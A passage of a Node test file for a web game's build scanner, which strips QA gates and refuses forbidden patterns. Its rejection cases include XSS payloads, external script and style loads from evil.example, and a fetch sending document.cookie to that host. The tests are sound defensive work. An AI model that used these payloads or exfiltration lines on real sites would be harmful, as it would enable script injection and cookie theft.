import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, writeFileSync, mkdtempSync, rmSync } from 'node:fs';
import { execFileSync } from 'node:child_process';
import os from 'node:os';
import path from 'node:path';
import stripQa from '../scripts/strip_qa.js';
import swCache from '../scripts/sw_cache.js';

const game = readFileSync(new URL('../js/game.js', import.meta.url), 'utf8');
const features = readFileSync(new URL('../js/features.js', import.meta.url), 'utf8');

test('public game.js has no QA bot/hook/level-jump gates', () => {
  const out = stripQa.stripBundleFile('js/game.js', game);
  assert.match(out, /const BOT = false;/);
  assert.match(out, /const QA_SPEED = 1;/);
  assert.match(out, /const LQ = null/);
  assert.ok(!out.includes('window.__elah'));
  assert.ok(!out.includes("'qaSpeed'") && !out.includes("'botMenu'"));
});

test('public features.js keeps online/realism/dev hidden', () => {
  const out = stripQa.stripBundleFile('js/features.js', features);
  assert.match(out, /const devOnline = false;/);
  assert.match(out, /realismPreview: false,/);
  assert.match(out, /proceduralArena: false,/);
});

test('§66 alternate query-gate spellings fail verification', () => {
  assert.throws(() => stripQa.assertNoQa('js/extra.js', "const q=new URLSearchParams(location.search); if(q.get(`online`)==='1'){}"), /forbidden QA pattern|URLSearchParams/);
  assert.throws(() => stripQa.assertNoQa('js/extra.js', "if(location.search.includes('bot')){}"), /forbidden QA pattern/);
  assert.throws(() => stripQa.assertNoQa('js/extra.js', "const q=new URLSearchParams(location.href);"), /forbidden QA pattern|URLSearchParams/);
  assert.throws(() => stripQa.assertNoQa('js/features.js', 'const devOnline = true; proceduralArena: false, realismPreview: false,'), /expected stripped assignment/);
});

test('strip fails loudly if source drifts', () => {
  assert.throws(() => stripQa.stripGameJs('const BOT = true;'), /expected source not found/);
});

test('stripped game.js still parses (multi-line __elah object removed whole)', t => {
  const out = stripQa.stripBundleFile('js/game.js', game);
  assert.ok(!out.includes('faceshot') && !out.includes('lineup('), 'orphaned __elah methods left behind');
  const dir = mkdtempSync(path.join(os.tmpdir(), 'elah-strip-'));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const file = path.join(dir, 'game.mjs');
  writeFileSync(file, out);
  execFileSync(process.execPath, ['--check', file]); // throws on SyntaxError
  const feat = path.join(dir, 'features.mjs');
  writeFileSync(feat, stripQa.stripBundleFile('js/features.js', features));
  execFileSync(process.execPath, ['--check', feat]);
});

test('§67 strip rejects alternate QA spellings', () => {
  for (const src of ["location.href.includes('online=1')","location['search']","Q['get']('bot')",
    "Q.get('bo' + 't')","document.URL.includes('bot')","globalThis.__elah = {}"])
    assert.throws(()=>stripQa.assertNoQa('js/extra.js',src),/forbidden/,src);
  stripQa.assertNoQa('js/extra.js',"location.href = location.pathname;"); // §105 bare new URL(location.href) alias now refused
});

test('§70 strip rejects search/searchParams/destructured-location spellings', () => {
  for (const src of [
    "const u = new URL(location.href); if (u.search.includes('online=1')) {}",
    "const u = new URL(location.href); if (u.searchParams.get?.('online') === '1') {}",
    "const { search } = location; if (search.includes('bot')) {}",
    "const { searchParams } = new URL(location.href); searchParams.has?.('dev');",
  ]) assert.throws(() => stripQa.assertNoQa('js/net.js', src), /forbidden/, src);
  // Ordinary navigation / String.search stay allowed.
  stripQa.assertNoQa('js/extra.js', "location.href = location.pathname; const ok = uri.search(/x/);");
});

test('§71 strip rejects alias/escaped/HTML QA spellings', () => {
  for (const src of ["params.toString().includes('online=1')","const s=location.search; s.includes('online=1')",
    "params.get('on\\u006cine')","window['__el'+'ah']={}"])
    assert.throws(()=>stripQa.assertNoQa('js/net.js',src),/forbidden/,src);
  assert.throws(()=>stripQa.assertNoQa('index.html',"<script>window.__elah={}</script>"),/forbidden/);
  assert.throws(()=>stripQa.assertNoQa('index.html','<script src="https://evil.example/x.js"></script>'),/external script/);
  stripQa.assertNoQa('page.html' /* §80 benign snippet, CSP pin applies to index/credits */,'<script src="js/game.js"></script>');
});

test('§72 strip rejects bound-alias/concat/external-script spellings', () => {
  for (const src of ["const g=params.get.bind(params); if(g('online')==='1'){}",
    "const s=window['loc'+'ation'].search; if(s.includes('onl'+'ine=1')){}",
    "const s=location['sear'+'ch'];"])
    assert.throws(()=>stripQa.assertNoQa('js/net.js',src),/forbidden/,src);
  assert.throws(()=>stripQa.assertNoQa('index.html','<script src=https://evil.example/x.js></script>'),/external script/);
  assert.throws(()=>stripQa.assertNoQa('index.html','<script data-x=">" src="https://evil.example/x.js"></script>'),/external script/);
  assert.throws(()=>stripQa.assertNoQa('index.html',"<script data-x='>' src='//evil.example/x.js'></script>"),/external script/);
  stripQa.assertNoQa('page.html' /* §80 benign snippet, CSP pin applies to index/credits */,'<script data-x=">" src="js/game.js"></script>');
  stripQa.assertNoQa('js/extra.js',"const o={}; o['lo'+'cal']=1;");
});

test('§73 strip removes query surface + rejects backtick/concat/entity/base spellings', () => {
  const gameOut = stripQa.stripBundleFile('js/game.js', game);
  assert.match(gameOut, /for \(const k of \['q','challenge','nomusic','intro'\]\)/);
  assert.ok(!gameOut.includes("const Q = new URLSearchParams(location.search);"), 'live full query object gone');
  const featOut = stripQa.stripBundleFile('js/features.js', features);
  assert.match(featOut, /const params = new URLSearchParams\(\);/);
  assert.ok(!featOut.includes('new URLSearchParams(location.search)'), 'features has no live query object');
  for (const src of [
    "params[`get`](`online`)==='1'",
    "params.get('on'+'line')",
    "params.get(`on${'line'}`)",
    "window[`__elah`]={}",
    "Q.get('b'+'ot')",
    "Q.get('o'+'nline')",
  ]) assert.throws(() => stripQa.assertNoQa('js/extra.js', src), /forbidden/, src);
  for (const html of [
    '<script src="&#104;ttps://evil.example/x.js"></script>',
    '<script src=" https://evil.example/x.js"></script>',
    '<script src="ht\ttps://evil.example/x.js"></script>',
    '<base href="https://evil.example/"><script src="js/game.js"></script>',
    '<base href="//evil.example/"><script src="js/game.js"></script>',
  ]) assert.throws(() => stripQa.assertNoQa('index.html', html), /external (script|base)/, html);
  stripQa.assertNoQa('page.html' /* §80 benign snippet, CSP pin applies to index/credits */, '<base href="./"><script src="js/game.js"></script>');
});

test('§75 strip rejects rewired FEATURES fields (Object.fromEntries query)', () => {
  const evil = "const params = new URLSearchParams(); const devOnline = false; " +
    "const q = Object.fromEntries(new URLSearchParams(location.search)); " +
    "export const FEATURES = Object.freeze({ online: q.online === '1', multiplayer: q.online === '1', " +
    "leaderboard: q.online === '1', proceduralArena: false, realismPreview: false, });";
  assert.throws(() => stripQa.assertNoQa('js/features.js', evil), /expected stripped assignment|forbidden|extra live/);
  const good = stripQa.stripBundleFile('js/features.js', features);
  assert.match(good, /online: devOnline,/);
});

test('§77 comment cannot satisfy gate checks; QA scan is not quadratic', () => {
  const evil = "const params = new URLSearchParams(); const devOnline = false;\n" +
    "export const FEATURES = Object.freeze({ online: true, // online: devOnline,\n" +
    "multiplayer: true, // multiplayer: devOnline,\nleaderboard: true, // leaderboard: devOnline,\n" +
    "proceduralArena: false, realismPreview: false, });";
  assert.throws(() => stripQa.assertNoQa('js/features.js', evil), /expected stripped assignment|forbidden enabled gate/);
  const t0 = Date.now();
  stripQa.assertNoQa('js/extra.js', '{ search '.repeat(1000));
  stripQa.assertNoQa('page.html' /* §80 benign snippet, CSP pin applies to index/credits */, '<script>'.repeat(20000));
  assert.ok(Date.now() - t0 < 2000, 'crafted inputs scan in bounded time');
  assert.throws(() => stripQa.assertNoQa('js/extra.js', 'const {search} = location;'), /forbidden/);
  assert.throws(() => stripQa.assertNoQa('js/extra.js', 'const {href, search} = window.location;'), /forbidden/);
});

test('§78 duplicate properties and block comments cannot enable gates', () => {
  const good = stripQa.stripBundleFile('js/features.js', features);
  assert.throws(() => stripQa.assertNoQa('js/features.js',
    good.replace('online: devOnline,', 'online: devOnline, online: !false,')), /exactly once/);
  assert.throws(() => stripQa.assertNoQa('js/features.js',
    '/* const params = new URLSearchParams(); const devOnline = false; online: devOnline, multiplayer: devOnline, ' +
    'leaderboard: devOnline, proceduralArena: false, realismPreview: false, */ let devOnline = true;'), /expected stripped/);
  assert.throws(() => stripQa.assertNoQa('js/net.js',
    'Object.fromEntries(new URL(location.href).searchParams)'), /forbidden|outside gate files/);
  assert.throws(() => stripQa.assertNoQa('index.html',
    "<script>location.search='?online'+'=1'</script>"), /forbidden/);
  const gameGood = stripQa.stripBundleFile('js/game.js', game);
  assert.throws(() => stripQa.assertNoQa('js/game.js',
    gameGood.replace('const BOT = false;', '/* const BOT = false; */ let BOT = true;')), /expected stripped|exactly once/);
});

test('§79 computed/spread/quoted FEATURES duplicates cannot enable gates', () => {
  const good = stripQa.stripBundleFile('js/features.js', features);
  for (const evil of [
    good.replace('online: devOnline,', "online: devOnline, ['online']: true,"),
    good.replace('online: devOnline,', "online: devOnline, ...{ online: true },"),
    good.replace('online: devOnline,', "online: devOnline, 'online': true,"),
    good.replace('Object.freeze({', '{').replace('});', '};'),
  ]) assert.throws(() => stripQa.assertNoQa('js/features.js', evil), /exact frozen gate shape|exactly once/, evil);
});

test('§80 HTML/SVG script surface and CSP meta pinned', () => {
  const index = readFileSync(new URL('../index.html', import.meta.url), 'utf8');
  const credits = readFileSync(new URL('../credits.html', import.meta.url), 'utf8');
  stripQa.assertNoQa('index.html', index);
  stripQa.assertNoQa('credits.html', credits);
  stripQa.assertNoQa('icon.svg', readFileSync(new URL('../icon.svg', import.meta.url), 'utf8'));
  for (const [label, src] of [
    ['index.html', index.replace('</body>', '<body onload="alert(1)"></body>')],
    ['index.html', index.replace("script-src 'self'", "script-src 'unsafe-inline'")],
    ['credits.html', '<!doctype html>credits'],
    ['assets/card.svg', '<svg><script>alert(1)</script></svg>'],
    ['assets/card.svg', '<svg><a href="https://evil.example/">x</a></svg>'],
    ['index.html', index + '<a href="javascript:alert(1)">x</a>'],
    ['index.html', index + '<meta http-equiv="refresh" content="0;url=https://evil.example/">'],
    ['index.html', index + '<iframe src="https://evil.example/"></iframe>'],
  ]) assert.throws(() => stripQa.assertNoQa(label, src), /inline handler|CSP meta/, label + src.slice(0, 40));
  // Double-quoted concatenation spelling refused by builder (server parity).
  assert.throws(() => stripQa.assertNoQa('js/extra.js', 'const v = window["loc"+"ation"]["sea"+"rch"];'), /forbidden/);
});

test('§81 meta-refresh quote, SVG handler spacing, manifest/CSS, baseURI gate', () => {
  for (const [label, src] of [
    ['index.html', '<meta data-x=">" http-equiv="refresh" content="0;url=https://evil.example/">'],
    ['assets/card.svg', '<svg\nonload=alert(1)></svg>'],
    ['assets/card.svg', '<svg/onload=alert(1)></svg>'],
    ['manifest.webmanifest', JSON.stringify({ start_url: 'https://evil.example/' })],
    ['style.css', '@import "https://evil.example/x.css";'],
    ['style.css', '.a{background:url(https://evil.example/x.png)}'],
    ['js/extra.js', 'if (document.baseURI.includes("online")) {}'],
    ['js/extra.js', 'const u = document.documentURI;'],
    ['js/extra.js', "Reflect.get(location, 'search');"],
    ['js/extra.js', "performance.getEntriesByType('navigation')[0].name;"],
  ]) assert.throws(() => stripQa.assertNoQa(label, src), /inline handler|external|forbidden/, label);
  stripQa.assertNoQa('page.html', '<div\tclass="x">ok</div>');
  stripQa.assertNoQa('style.css', '.a{background:url(data:image/png;base64,xx)}');
  stripQa.assertNoQa('manifest.webmanifest', readFileSync(new URL('../manifest.webmanifest', import.meta.url), 'utf8'));
  stripQa.assertNoQa('style.css', readFileSync(new URL('../style.css', import.meta.url), 'utf8'));
});

test('§84 QA gate scans are bounded and type-scoped', () => {
  const t0 = Date.now();
  assert.throws(() => stripQa.assertNoQa('credits.html', '<base '.repeat(16000)), /unclosed base tag|CSP meta/);
  assert.throws(() => stripQa.assertNoQa('credits.html', '<meta '.repeat(16000)), /unclosed meta tag|CSP meta|inline handler/);
  stripQa.assertNoQa('js/extra.js', 'Reflect.get(x,'.repeat(16000));
  stripQa.assertNoQa('style.css', '/*a'.repeat(32000));
  assert.ok(Date.now() - t0 < 2000, 'crafted gate input must not hang the builder');
  // Benign CSS the server used to refuse: comment URL + .search selector.
  stripQa.assertNoQa('style.css', '/* see url(https://example.invalid/x) */ .search .result{color:red}');
  stripQa.assertNoQa('js/extra.js', 'const s = params.toString();');
  assert.throws(() => stripQa.assertNoQa('js/extra.js', "const u=location.href;if(u.includes('\\u006Fnline=1')){}"), /forbidden/);
  assert.throws(() => stripQa.assertNoQa('manifest.webmanifest',
    JSON.stringify({ start_url: './?online=1', screenshots: [{ src: 'https://evil.example/x.png' }] })), /external manifest|forbidden/);
  assert.throws(() => stripQa.assertNoQa('index.html', '<meta data-x=">" http-equiv="refresh" content="0;url=https://evil.example/">'), /inline handler|CSP meta/);
});

test('§85 gate scans: navigation bound, overlapping tags, out-of-range entities', () => {
  const t0 = Date.now();
  stripQa.assertNoQa('js/extra.js', "performance.getEntriesByType('navigation')a".repeat(8000));
  stripQa.assertNoQa('credits.html', ('<meta '.repeat(1365) + '>').repeat(160) + '<meta http-equiv="Content-Security-Policy" content="default-src \'self\'; script-src \'self\' \'sha256-ysRZfogXlxawiIWfKBuUvk70uo71lbSjpW3k4AQhWl8=\'; style-src \'self\' \'unsafe-inline\'; img-src \'self\' data: blob:; media-src \'self\' blob:; font-src \'self\' data:; connect-src \'self\' blob:; worker-src \'self\'; object-src \'none\'; base-uri \'none\'; form-action \'self\'; frame-src \'none\'">');
  assert.ok(Date.now() - t0 < 2000, 'crafted gate input must not hang the builder');
  assert.throws(() => stripQa.assertNoQa('page.html', '<meta <meta http-equiv="refresh" content="0;url=https://evil.example/">'), /inline handler/);
  stripQa.assertNoQa('js/extra.js', "const s='&#x110000;';");
  stripQa.assertNoQa('style.css', ".x{content:'&#99999999;'}");
  stripQa.assertNoQa('page.html', '<p>&#x110000;</p>');
});

test('§86 gate spellings and nested script scan', () => {
  for (const src of [
    "const q = location['sea' + 'rch'];",
    'const s = String(location);',
    'const s = location.toString();',
    'const s = `${location}`;',
    "const s = '' + location;",
    "performance.getEntriesByType('navigation')\n[0].name;",
  ]) assert.throws(() => stripQa.assertNoQa('js/extra.js', src), /forbidden/, src);
  stripQa.assertNoQa('js/extra.js', "const p = '' + location.pathname; const s = String(params);");
  const t0 = Date.now();
  stripQa.assertNoQa('page.html', '<script>'.repeat(8000) + '</script>');
  assert.ok(Date.now() - t0 < 2000, 'nested script text must not rescan quadratically');
  assert.throws(
    () => stripQa.assertNoQa('page.html', '<script><script>const s = String(location);</script>'),
    /forbidden/, 'probe inside the outermost script body is still refused');
});

test('§87 destructured-location scan is linear and still refuses', () => {
  const t0 = Date.now();
  stripQa.assertNoQa('js/extra.js', '{' + 'search '.repeat(16000));
  assert.ok(Date.now() - t0 < 2000, 'crafted brace input must not hang the builder');
  assert.throws(() => stripQa.assertNoQa('js/extra.js', 'const {search} = location;'), /forbidden/);
  assert.throws(() => stripQa.assertNoQa('js/extra.js', 'const {href: h, x} = document.location;'), /forbidden/);
  stripQa.assertNoQa('js/extra.js', 'const {search} = params; const o = {href: 1};');
});

test('§89 raw-query gate spellings in gate files refused; precache subset verified', async () => {
  const fs = await import('node:fs'); const { createRequire } = await import('node:module'); const require = createRequire(import.meta.url);
  const game = stripQa.stripBundleFile('js/game.js', fs.readFileSync(new URL('../js/game.js', import.meta.url), 'utf8'));
  const features = stripQa.stripBundleFile('js/features.js', fs.readFileSync(new URL('../js/features.js', import.meta.url), 'utf8'));
  for (const [label, base] of [['js/game.js', game], ['js/features.js', features]]) {
    for (const src of [
      "const p = new URL(location.href).searchParams; if (p.toString().includes('online')) {}",
      "const s = (location.search); if (s.includes('online')) {}",
      "const q = new URLSearchParams(location.search); if (q.toString().includes('online')) {}",
    ]) assert.throws(() => stripQa.assertNoQa(label, base + '\n' + src), /forbidden|raw searchParams|extra live/, label + ' ' + src);
  }
  const { verifySwCache } = require('../scripts/sw_cache.js');
  const os = require('node:os'); const path = require('node:path'); const crypto = require('node:crypto');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-sw89-'));
  fs.writeFileSync(path.join(dir, 'index.html'), 'x');
  const swBody = "const PRECACHE = ['./index.html', './js/missing-critical.js']; const PRECACHE_OPTIONAL = []; const CACHE='elah-__ELAH_CACHE_HASH__-v1';";
  const hash = crypto.createHash('sha256');
  hash.update('sw.js').update('\0').update(swBody).update('\0');
  hash.update('index.html').update('\0').update('x').update('\0');
  fs.writeFileSync(path.join(dir, 'sw.js'), swBody.replaceAll('__ELAH_CACHE_HASH__', hash.digest('hex').slice(0, 12)));
  assert.equal(verifySwCache(dir, ['index.html', 'sw.js']), false, 'missing precache file must fail verify');
});

test('§90 normalised gate scan rejects equivalent query spellings', () => {
  for (const src of [
    "const x = self.location.search;", "const x = top.location.search;",
    "const x = parent.location.search;", "const x = new URL(location.href).search;",
    "const x = location.href.split('?')[1];", "const x = location[`search`];",
    "const x = window[`location`].search;", "const x = globalThis[`location`][`search`];",
    "const x = document[`URL`];", "const x = Q.get.call(Q, 'online');",
    "const x = Q.get.apply(Q, ['online']);", "const x = Q['g\\x65t']('online');",
    "const x = Q.get('on\\x6cine');", "const x = Q.get('on\\u{6c}ine');",
    "const x = \\u{6c}ocation.search;", "const x = window['__\\x65lah'];",
    "const x = performance.getEntries()[0].name;",
    "const x = performance.getEntriesByType('navigation')[0]['name'];",
    "const {searchParams: sp} = new URL(location.href); const y = sp.toString();",
  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  stripQa.assertNoQa('js/other.js', "location.href = location.pathname; const ok = uri.search(/x/);");
});

test('§91 optional-chaining/parenthesised/template/href-alias gate spellings refused', () => {
  for (const src of [
    "const s = (location).search;", "const s = location?.search;",
    "const s = window?.location?.search;", "const h = location?.href;",
    "const h = location.href; if (h.split('?')[1]) enable();",
    "const s = location[`sea${'rch'}`];",
    "if (location?.search === '?online' + '=1') enable();",
    "const s = (window.location)?.search;",
  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  // Exact shipped href constructions stay allowed.
  stripQa.assertNoQa('js/pwa.js', "const scope = new URL('.', location.href).pathname; location.href = location.pathname; const ok = a?.b;"); // §105 exact shipped scope construction only
});

test('§92 two-step alias, import.meta, hash/nav gate probes refused; whitespace cannot hang scan', () => {
  for (const src of [
    'const L = location; const s = L.search;',
    'const L = location; const h = L.href;',
    'const d = document; if (d.URL.includes(1)) enable();',
    "if (import.meta.url.includes('online')) enable();",
    "if (location.hash.includes('online')) enable();",
    "if (location.hash === '#bot') enable();",
    "const e = performance.getEntriesByType('navigation')[0]; if (e.name.includes('online')) enable();",
    "x.get" + ' '.repeat(200) + "('online')",
  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  // Shipped constructions stay allowed.
  stripQa.assertNoQa('js/other.js',
    "const cp = { location: 'THE VALLEY' }; announce(cp.location); if (location.hash.startsWith('#coop=')) join(); const nav = performance.getEntriesByType('navigation')[0]; const d = nav && nav.duration;");
  const t0 = Date.now();
  stripQa.assertNoQa('js/other.js', 'x.get' + ' '.repeat(32000) + '!');
  stripQa.assertNoQa('style.css', 'a{background:url(' + ' '.repeat(32000) + '!)}');
  assert.ok(Date.now() - t0 < 2000, 'crafted whitespace scan stays fast');
  const { precacheLists } = swCache;
  const t1 = Date.now();
  assert.throws(() => precacheLists('const PRECACHE = ['.repeat(8000)), /PRECACHE/); // §94 alias scan refuses first, still fast
  assert.ok(Date.now() - t1 < 2000, 'crafted precache scan stays fast');
});

test('§94 expression-position alias and precache alias/spread refused', () => {
  for (const src of [
    'const L = true && location; const q = L.search;',
    'const [L] = [location]; const q = L.search;',
    'const L = 1 ? location : null;',
    'const L = location || null;',
    'const [d] = [document]; if (d.URL) enable();',
    "const e = performance.getEntriesByType('navigation'); if (e[0].name) enable();",
  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  stripQa.assertNoQa('js/other.js', 'location.reload(); const o = { location: 1 }; announce(o.location);');
  const { precacheLists } = swCache;
  const base = "const PRECACHE = ['./index.html'];\nconst PRECACHE_OPTIONAL = [];\nObject.freeze(PRECACHE); Object.freeze(PRECACHE_OPTIONAL);\ncache.addAll(PRECACHE.map(p => p)); const pinned = [...PRECACHE, ...PRECACHE_OPTIONAL]; for (const path of PRECACHE) use(path);";
  assert.deepEqual(precacheLists(base).critical, ['index.html']);
  for (const mut of [
    base.replace('Object.freeze', "const P = true && PRECACHE; P.push('./js/net.js'); Object.freeze"),
    base.replace('cache.addAll(PRECACHE.map', "cache.addAll([...PRECACHE, './js/net.js'].map"),
    base.replace('Object.freeze', "PRECACHE.push('./js/net.js'); Object.freeze"),
  ]) assert.throws(() => precacheLists(mut), /PRECACHE/, mut);
});

test('§95 fake literal gate text, comment-split members, non-JS script src refused', () => {
  const fakeFeatures = 'const fake = "const params = new URLSearchParams(); const devOnline = false; export const FEATURES = Object.freeze({ online: devOnline, multiplayer: devOnline, leaderboard: devOnline, proceduralArena: false, realismPreview: false, });";\n'
    + "export const FEATURES = Object.freeze({ ['online']: true, ['multiplayer']: true, ['leaderboard']: true, ['proceduralArena']: true, ['realismPreview']: true });";
  assert.throws(() => stripQa.assertNoQa('js/features.js', fakeFeatures), /expected stripped assignment|exact frozen|must appear exactly once/);
  const fakeRegex = 'const fake = /const params = new URLSearchParams\\(\\); const devOnline = false;/;\n'
    + "export const FEATURES = Object.freeze({ ['online']: true, multiplayer: true, leaderboard: true, proceduralArena: false, realismPreview: false });";
  assert.throws(() => stripQa.assertNoQa('js/features.js', fakeRegex), /expected stripped assignment|exact frozen|must appear exactly once|non-stripped/);
  for (const src of [
    'const s = location/*x*/.search;',
    'const L = window/*x*/.location; const s = L.search;',
    'const d = document/*x*/.URL;',
    'window/*x*/.__elah = {};',
    'const s = location//x\n.search;',
  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  // A regex containing // is not a comment; shipped spellings stay allowed.
  stripQa.assertNoQa('js/other.js', "const re = /https:\\/\\//; location.reload();");
  const csp = 'http-equiv="Content-Security-Policy" content="default-src \'self\'; script-src \'self\' \'sha256-ysRZfogXlxawiIWfKBuUvk70uo71lbSjpW3k4AQhWl8=\'; style-src \'self\' \'unsafe-inline\'; img-src \'self\' data: blob:; media-src \'self\' blob:; font-src \'self\' data:; connect-src \'self\' blob:; worker-src \'self\'; object-src \'none\'; base-uri \'none\'; form-action \'self\'; frame-src \'none\'"';
  for (const src of ['credits.txt', 'style.css', 'assets/icon.svg', '../js/game.js', 'js/game.js?x=1']) {
    assert.throws(() => stripQa.assertNoQa('index.html', `<meta ${csp}><script src="${src}"></script>`), /script src outside/, src);
  }
  stripQa.assertNoQa('index.html', `<meta ${csp}><script src="js/pwa.js" defer></script><script type="module" src="js/game.js"></script>`);
});

test('§97 external scan: CSS escapes, image-set, manifest and HTML refs', () => {
  const cssCases = [
    String.raw`a{background:url(\68ttps://evil.example/x.png)}`,
    String.raw`a{background:url("https\3a//evil.example/x.png")}`,
    String.raw`a{background:u\72l(https://evil.example/x.png)}`,
    String.raw`@\69mport "https://evil.example/x.css";`,
    String.raw`a{background:url(\/\/evil.example/x.png)}`,
    'a{background:image-set("https://evil.example/x.png" 1x)}',
  ];
  for (const src of cssCases) assert.throws(() => stripQa.assertNoQa('style.css', src), /external CSS/, src);
  assert.doesNotThrow(() => stripQa.assertNoQa('style.css', '@font-face{src:url(data:font/woff2;base64,AAAA)}'));
  const man = (o) => JSON.stringify(o);
  for (const src of [
    man({ start_url: '\\\\evil.example/' }), man({ start_url: '\\/\\/evil.example/' }),
    man({ start_url: '\u0001https://evil.example/' }), man({ start_url: 'ht\ttps://evil.example/' }),
    man({ shortcuts: [{ url: './', icons: [{ src: 'https://evil.example/i.png' }] }] }),
    man({ share_target: { action: 'https://evil.example/share' } }),
  ]) assert.throws(() => stripQa.assertNoQa('manifest.webmanifest', src), /external manifest/, src);
  assert.doesNotThrow(() => stripQa.assertNoQa('manifest.webmanifest', man({ start_url: './', related_applications: [{ platform: 'webapp', url: 'https://example.com/manifest.json' }] })));
  const csp = '<meta http-equiv="Content-Security-Policy" content="default-src \'self\'; script-src \'self\' \'sha256-ysRZfogXlxawiIWfKBuUvk70uo71lbSjpW3k4AQhWl8=\'; style-src \'self\' \'unsafe-inline\'; img-src \'self\' data: blob:; media-src \'self\' blob:; font-src \'self\' data:; connect-src \'self\' blob:; worker-src \'self\'; object-src \'none\'; base-uri \'none\'; form-action \'self\'; frame-src \'none\'">';
  for (const src of [
    csp + '<style>@import "https://evil.example/x.css";</style>',
    csp + '<link rel="stylesheet" href="https://evil.example/x.css">',
    csp + '<img src="https://evil.example/x.png">',
    csp + '<div style="background:url(https://evil.example/x.png)"></div>',
  ]) assert.throws(() => stripQa.assertNoQa('index.html', src), /external/, src);
  assert.doesNotThrow(() => stripQa.assertNoQa('credits.html', csp + '<a href="https://kenney.nl">Kenney</a><img src="og.jpg">'));
  assert.throws(() => stripQa.assertNoQa('icon.svg', '<svg><style>@import "https://evil.example/x.css";</style></svg>'), /external CSS/);
});

test('§98 CSP meta must be real and early; srcset/poster/ping/use/image/importmap scanned; style scan linear', () => {
  const csp = '<meta http-equiv="Content-Security-Policy" content="default-src \'self\'; script-src \'self\' \'sha256-ysRZfogXlxawiIWfKBuUvk70uo71lbSjpW3k4AQhWl8=\'; style-src \'self\' \'unsafe-inline\'; img-src \'self\' data: blob:; media-src \'self\' blob:; font-src \'self\' data:; connect-src \'self\' blob:; worker-src \'self\'; object-src \'none\'; base-uri \'none\'; form-action \'self\'; frame-src \'none\'">';
  // Commented-out, templated, or late CSP applies no policy.
  assert.throws(() => stripQa.assertNoQa('index.html', '<!--' + csp + '--><p>x</p>'), /CSP meta/);
  assert.throws(() => stripQa.assertNoQa('index.html', '<template>' + csp + '</template>'), /CSP meta/);
  assert.throws(() => stripQa.assertNoQa('index.html', '<script src="js/pwa.js"></script>' + csp), /CSP meta/);
  assert.doesNotThrow(() => stripQa.assertNoQa('index.html', csp + '<script src="js/pwa.js"></script>'));
  for (const src of [
    '<img src="og.jpg" srcset="https://evil.example/x.png 1x">',
    '<source srcset="//evil.example/x.png 1x">',
    '<video poster="https://evil.example/p.jpg"></video>',
    '<link rel="preload" as="image" imagesrcset="https://evil.example/x.png 1x" href="og.jpg">',
    '<a href="credits.html" ping="https://evil.example/ping">x</a>',
    '<svg><use href="https://evil.example/s.svg#x"></use></svg>',
    '<svg><image href="https://evil.example/x.png"></image></svg>',
    '<script type="importmap">{"imports":{"three":"https://evil.example/three.js"}}</script>',
  ]) assert.throws(() => stripQa.assertNoQa('index.html', csp + src), /external/, src);
  assert.doesNotThrow(() => stripQa.assertNoQa('index.html', csp + '<img src="og.jpg" srcset="og.jpg 1x, assets/icon-192.png 2x"><a href="https://kenney.nl">k</a>'));
  for (const src of [
    "fetch('https://evil.example/' + document.cookie)",
    "import('https://evil.example/x.js')",
    "navigator.sendBeacon('https://evil.example/', 'x')",
    "const i = new Image(); i.src = 'https://evil.example/x.png';",
    "import x from 'https://evil.example/x.js';",
  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  const t0 = Date.now();
  assert.throws(() => stripQa.assertNoQa('index.html', csp + '<style>'.repeat(40000)), /style/);
  assert.ok(Date.now() - t0 < 2000, 'unclosed style scan is linear, not quadratic');
});

test('§99 attribute tokenizer: fake CSP in RCDATA, hidden external attrs, WHATWG URL forms', () => {
  const csp = '<meta http-equiv="Content-Security-Policy" content="default-src \'self\'; script-src \'self\' \'sha256-ysRZfogXlxawiIWfKBuUvk70uo71lbSjpW3k4AQhWl8=\'; style-src \'self\' \'unsafe-inline\'; img-src \'self\' data: blob:; media-src \'self\' blob:; font-src \'self\' data:; connect-src \'self\' blob:; worker-src \'self\'; object-src \'none\'; base-uri \'none\'; form-action \'self\'; frame-src \'none\'">';
  for (const src of ['<title>' + csp + '</title>', '<textarea>' + csp + '</textarea>',
    '<xmp>' + csp + '</xmp>', '<svg>' + csp + '</svg>',
    '<meta data-x="http-equiv=content-security-policy " data-y=\'content="x"\'>'])
    assert.throws(() => stripQa.assertNoQa('index.html', src), /CSP meta/, src.slice(0, 60));
  for (const src of [
    '<script data-x="src=js/game.js " src="https://evil.example/x.js"></script>',
    '<img data-x="src=og.jpg " src="https://evil.example/x.png">',
    '<link data-x="href=style.css " href="https://evil.example/x.css" rel="stylesheet">',
    '<base data-x="href=./ " href="https://evil.example/">',
    String.raw`<img src="/\evil.example/x.png">`,
    String.raw`<img srcset="/\evil.example/x.png 1x">`,
    '<div style=background:url(https://evil.example/x.png)></div>',
  ]) assert.throws(() => stripQa.assertNoQa('index.html', csp + src), /external/, src);
  for (const src of [
    "fetch('https:evil.example/x')", "fetch(' https://evil.example/x')",
    String.raw`fetch('/\\evil.example/x')`, "fetch('https:' + '//evil.example/x')",
    "import('https:evil.example/x.js')", "navigator.sendBeacon('https:evil.example/x')",
    "new WebSocket('wss://evil.example')", "new Worker('https://evil.example/w.js')",
    "const x = new XMLHttpRequest(); x.open('GET', 'https://evil.example/x');",
    "const i = new Image(); i.src = ' https://evil.example/x.png';",
  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  assert.doesNotThrow(() => stripQa.assertNoQa('index.html', csp + '<script src="js/pwa.js"></script><img src="og.jpg">'));
  assert.doesNotThrow(() => stripQa.assertNoQa('js/other.js', "fetch('/api/scores'); fetch('audio/x.ogg'); const ws = new WebSocket(url);"));
});

test('§100 hash gate-probe spellings refused; shipped #coop= allowed', () => {
  for (const src of [
    "if (location.hash.slice(1) === 'online') enable();",
    "if (location.hash.endsWith('bot')) enable();",
    "if (location.hash.startsWith('#online')) enable();",
    "const h = location.hash; if (h.endsWith('bot')) enable();",
    "const h = location.hash; if (h.slice(1) === 'online') enable();",
    "if (location.hash === '#' + 'online') enable();",
